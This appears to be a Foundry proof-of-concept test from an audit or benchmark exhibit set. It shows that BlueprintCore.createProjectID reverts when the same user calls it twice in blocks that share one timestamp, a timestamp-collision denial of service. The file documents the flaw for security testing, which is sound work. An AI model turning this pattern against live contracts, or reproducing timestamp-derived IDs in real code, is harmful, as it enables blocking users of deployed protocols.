// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_534_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        _attacker(user);
        _victim(user);
        _protocol(address(blueprint));

        uint256 ts = block.timestamp;

        // First block at timestamp ts: legitimate createProjectID succeeds.
        vm.roll(block.number + 1);
        vm.warp(ts);
        vm.prank(user);
        bool okBefore = _probe(
            "same_ts_createProjectID",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createProjectID, ())
        );
        assertTrue(okBefore, "first createProjectID should succeed");

        // Consecutive block with identical timestamp (coarse L2/sequencer granularity).
        vm.roll(block.number + 1);
        vm.warp(ts);
        vm.prank(user);
        bool okAfter = _probe(
            "same_ts_createProjectID",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createProjectID, ())
        );
        assertFalse(okAfter, "second createProjectID in same timestamp should collide/revert");
    }
}
